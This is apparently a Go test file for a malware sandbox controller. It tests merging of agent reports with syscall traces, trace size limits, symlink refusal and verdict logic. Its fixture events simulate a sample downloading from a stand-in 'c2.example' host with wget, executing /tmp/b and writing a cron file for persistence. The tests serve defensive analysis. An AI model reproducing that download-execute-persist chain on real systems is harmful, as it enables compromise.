package detonation

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/detonation/agentreport"
	"github.com/harperaa/gideon/v3/internal/detonation/trace"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func traceConfig(mode string) TraceConfig {
	return TraceConfig{Mode: mode, MaxBytes: 64 << 10, MaxEvents: 100, MassFileChanges: 10, MassFileWindow: 10 * time.Second}
}

func traceLine(pid int, rest string) string {
	return fmt.Sprintf(`{"ts":"2026-01-01T12:00:00.000000001Z","pid":%d,"ppid":2,"tid":%d,"comm":"x","class":%s}`+"\n", pid, pid, rest)
}

func writeTrace(job Job, content string) error {
	return os.WriteFile(filepath.Join(job.OutputDir, trace.FileName), []byte(content), 0o600)
}

func TestController_MergesTheTrace(t *testing.T) {
	config := testConfig(t)
	config.Trace = traceConfig(TraceRequired)
	raw := traceLine(3, `"process_exec","path":"/usr/bin/wget","argv":["wget","http://c2.example/a"],"cwd":"/","result":0`) +
		traceLine(4, `"process_exec","path":"/tmp/b","argv":["/tmp/b"],"cwd":"/","result":0`) +
		traceLine(3, `"net_socket","family":"AF_INET","type":"SOCK_STREAM","result":3`) +
		traceLine(3, `"net_connect","fd":3,"family":"AF_INET","address":"192.0.2.1","port":80,"result":-101`) +
		traceLine(3, `"net_connect","fd":3,"family":"AF_INET","address":"192.0.2.2","port":81,"result":-101`) +
		traceLine(4, `"file_write","path":"/tmp/a","bytes":1`) +
		traceLine(4, `"file_write","path":"/etc/cron.d/x","bytes":7`) +
		traceLine(4, `"later_class"`)
	c, tr := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error {
		report := agentReport(job.SHA256)
		report.Processes = []agentreport.Process{{PID: 2, PPID: 1, Command: "sh sample"}, {PID: 3, PPID: 2, Command: "wget http://c2.example/a"}}
		report.Files = []agentreport.File{{Path: "/tmp/a", Operation: agentreport.OperationCreated, Size: 1}, {Path: "/tmp/c", Operation: agentreport.OperationCreated}}
		report.Connections = []agentreport.Connection{{Protocol: "tcp", Address: "192.0.2.1", Port: 80, State: agentreport.StateAttempted}}
		return errors.Join(writeAgentReport(job, report), writeTrace(job, raw))
	}})
	report, err := c.RunOne(testContext(t), hashOf(script), false)
	require.NoError(t, err)
	require.Equal(t, StatusCompleted, report.Status, "%v", report.Errors)

	agent, traced, both := []string{SourceAgent}, []string{SourceTrace}, []string{SourceAgent, SourceTrace}
	assert.Equal(t, []Process{
		{PID: 2, PPID: 1, Command: "sh sample", Sources: agent},
		{PID: 3, PPID: 2, Command: "wget hxxp://c2[.]example/a", Sources: both},
		{PID: 4, PPID: 2, Command: "/tmp/b", Sources: traced},
	}, report.Processes)
	assert.Equal(t, []File{
		{Path: "/tmp/a", Operation: agentreport.OperationCreated, Size: 1, Sources: both},
		{Path: "/tmp/c", Operation: agentreport.OperationCreated, Sources: agent},
		{Path: "/etc/cron.d/x", Operation: OperationWritten, Size: 7, Sources: traced},
	}, report.FilesWritten)
	assert.Equal(t, []Connection{
		{Protocol: "tcp", Address: "192[.]0[.]2[.]1", Port: 80, State: agentreport.StateAttempted, PID: 3, Sources: both},
		{Protocol: "tcp", Address: "192[.]0[.]2[.]2", Port: 81, State: agentreport.StateAttempted, PID: 3, Sources: traced},
	}, report.ConnectionAttempts)
	assert.Equal(t, []string{reasonNetwork, reasonPersistence, reasonAlert}, report.VerdictReasons)

	require.NotNil(t, report.Trace)
	assert.Equal(t, 7, report.Trace.Events)
	assert.Equal(t, 1, report.Trace.UnknownClasses)
	assert.Equal(t, trace.SeverityHigh, report.Trace.MaxSeverity)
	assert.NotEmpty(t, report.Trace.Notable)

	kept := filepath.Join(config.Reports, report.Trace.RawFile)
	assert.Equal(t, filepath.Join(config.Reports, hashOf(script)+".trace.ndjson"), kept)
	data, err := os.ReadFile(kept)
	require.NoError(t, err)
	assert.Equal(t, raw, string(data))
	info, err := os.Stat(kept)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())

	events := tr.named(EventMsg)
	require.Len(t, events, 1)
	assert.Equal(t, trace.SeverityHigh, events[0].MaxSeverity)
	require.Len(t, events[0].Alerts, len(report.Trace.Alerts))
	assert.Equal(t, tracer.Alert(report.Trace.Alerts[0]), events[0].Alerts[0])
	assert.Equal(t, both, events[0].Detonation.Processes[1].Sources)
	assert.Equal(t, traced, events[0].Detonation.FilesWritten[2].Sources)
	assert.Equal(t, traced, events[0].Detonation.ConnectionAttempts[1].Sources)
}

func TestController_TraceModes(t *testing.T) {
	good := traceLine(3, `"file_unlink","path":"/a"`)
	secret := filepath.Join(t.TempDir(), "secret")
	require.NoError(t, os.WriteFile(secret, []byte(good), 0o600))
	put := func(content string) func(Job) error {
		return func(job Job) error { return writeTrace(job, content) }
	}
	for name, tc := range map[string]struct {
		leave func(Job) error
		// The errors in each mode. An empty one means a report with a trace.
		optional, required string
		// noTrace is set when the optional mode has nothing to use.
		noTrace bool
	}{
		"good":        {leave: put(good)},
		"missing":     {leave: func(Job) error { return nil }, optional: "no trace", required: "is missing", noTrace: true},
		"empty":       {leave: put(""), required: "no events"},
		"oversize":    {leave: put(strings.Repeat(good, 64<<10/len(good)+1)), required: "too large"},
		"many lines":  {leave: put(strings.Repeat(good, 101)), required: "too many events"},
		"cut":         {leave: put(good + good[:30]), required: "not complete"},
		"bad UTF-8":   {leave: put(good + traceLine(3, `"file_unlink","path":"/`+"\xff"+`"`)), required: "malformed"},
		"not JSON":    {leave: put(good + "x\n"), required: "malformed"},
		"other class": {leave: put(good + traceLine(3, `"other"`))},
	} {
		for mode, want := range map[string]string{TraceOptional: tc.optional, TraceRequired: tc.required} {
			t.Run(name+" "+mode, func(t *testing.T) {
				config := testConfig(t)
				config.Trace = traceConfig(mode)
				c, _ := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error {
					return errors.Join(writeAgentReport(job, agentReport(job.SHA256)), tc.leave(job))
				}})
				report, err := c.RunOne(testContext(t), hashOf(script), false)
				require.NoError(t, err)
				if want != "" {
					require.NotEmpty(t, report.Errors)
					assert.Contains(t, report.Errors[0], want)
				} else {
					assert.Empty(t, report.Errors)
				}
				kept := filepath.Join(config.Reports, hashOf(script)+traceSuffix)
				if mode == TraceRequired && want != "" {
					assert.Equal(t, StatusInvalidOutput, report.Status)
					assert.Empty(t, report.Execution, "nothing of the output is used")
					assert.Nil(t, report.Trace)
					assert.NoFileExists(t, kept)
					return
				}
				assert.Equal(t, StatusCompleted, report.Status)
				if tc.noTrace {
					assert.Nil(t, report.Trace)
					assert.NoFileExists(t, kept)
					return
				}
				require.NotNil(t, report.Trace)
				info, err := os.Stat(kept)
				require.NoError(t, err)
				assert.LessOrEqual(t, info.Size(), config.Trace.MaxBytes)
			})
		}
	}

	for _, mode := range []string{TraceOptional, TraceRequired} {
		t.Run("link "+mode, func(t *testing.T) {
			config := testConfig(t)
			config.Trace = traceConfig(mode)
			c, _ := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error {
				return errors.Join(writeAgentReport(job, agentReport(job.SHA256)), os.Symlink(secret, filepath.Join(job.OutputDir, trace.FileName)))
			}})
			report, err := c.RunOne(testContext(t), hashOf(script), false)
			require.NoError(t, err)
			assert.Equal(t, StatusInvalidOutput, report.Status)
			assert.Contains(t, report.Errors[0], "not a regular file")
		})
	}
	t.Run("off", func(t *testing.T) {
		c, _ := startController(t, testConfig(t), FakeRunner{Script: func(_ context.Context, job Job) error {
			return errors.Join(writeAgentReport(job, agentReport(job.SHA256)), writeTrace(job, good))
		}})
		report, err := c.RunOne(testContext(t), hashOf(script), false)
		require.NoError(t, err)
		assert.Equal(t, StatusInvalidOutput, report.Status)
		assert.Contains(t, report.Errors[0], "is off")
	})
}

func TestController_TraceOfAnEarlierRunIsRemoved(t *testing.T) {
	config := testConfig(t)
	config.Trace = traceConfig(TraceOptional)
	content := traceLine(3, `"file_unlink","path":"/a"`)
	c, _ := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error {
		err := writeAgentReport(job, agentReport(job.SHA256))
		if content != "" {
			err = errors.Join(err, writeTrace(job, content))
		}
		return err
	}})
	kept := filepath.Join(config.Reports, hashOf(script)+traceSuffix)
	_, err := c.RunOne(testContext(t), hashOf(script), false)
	require.NoError(t, err)
	assert.FileExists(t, kept)
	content = ""
	report, err := c.RunOne(testContext(t), hashOf(script), true)
	require.NoError(t, err)
	assert.Nil(t, report.Trace)
	assert.NoFileExists(t, kept)
}

func TestController_RawTraceRespectsTheSizeLimit(t *testing.T) {
	config := testConfig(t)
	config.Trace = traceConfig(TraceOptional)
	config.MaxReportsBytes = 2000
	c, _ := startController(t, config, FakeRunner{Script: func(_ context.Context, job Job) error {
		return errors.Join(writeAgentReport(job, agentReport(job.SHA256)),
			writeTrace(job, strings.Repeat(traceLine(3, `"file_unlink","path":"/a"`), 50)))
	}})
	report, err := c.RunOne(testContext(t), hashOf(script), false)
	require.NoError(t, err)
	require.NotNil(t, report.Trace)
	assert.Empty(t, report.Trace.RawFile)
	assert.Contains(t, report.Errors[0], "not kept")
}

func TestReport_TraceListsAreLimited(t *testing.T) {
	observed := agentReport(hashOf(script))
	traced := &trace.Result{}
	for i := range agentreport.MaxProcesses + 1 {
		traced.Processes = append(traced.Processes, trace.Process{PID: i + 1, Command: "x"})
		traced.Files = append(traced.Files, trace.File{Path: fmt.Sprintf("/a/%d", i)})
		traced.Connections = append(traced.Connections, trace.Connection{Protocol: "tcp", Address: "192.0.2.1", Port: i + 1, Established: true})
	}
	report := &Report{Status: StatusCompleted}
	report.addObservations(observed)
	report.addTrace(observed, traced)
	assert.Len(t, report.Processes, agentreport.MaxProcesses)
	assert.Len(t, report.FilesWritten, agentreport.MaxFiles)
	assert.Len(t, report.ConnectionAttempts, agentreport.MaxConnections)
	assert.Equal(t, agentreport.StateEstablished, report.ConnectionAttempts[0].State)
	assert.True(t, report.Truncated)
}

func TestReport_VerdictWithTrace(t *testing.T) {
	report := &Report{Status: StatusCompleted, Execution: agentreport.ExecutionStarted, Trace: &trace.Summary{MaxSeverity: trace.SeverityMedium}}
	report.decide()
	assert.Equal(t, VerdictNoIndicators, report.Verdict)
	report.Trace.Truncated = true
	report.decide()
	assert.Equal(t, VerdictInconclusive, report.Verdict)
	report.Trace.MaxSeverity = trace.SeverityCritical
	report.decide()
	assert.Equal(t, VerdictSuspicious, report.Verdict)
	assert.Equal(t, []string{reasonAlert}, report.VerdictReasons)
}

func TestStart_RefusesBadTraceSettings(t *testing.T) {
	for name, trace := range map[string]TraceConfig{
		"mode":   {Mode: "on"},
		"limits": {Mode: TraceOptional},
	} {
		t.Run(name, func(t *testing.T) {
			config := testConfig(t)
			config.Trace = trace
			_, err := Start(config, FakeRunner{}, &recordingTracer{})
			require.ErrorContains(t, err, "trace")
		})
	}
}
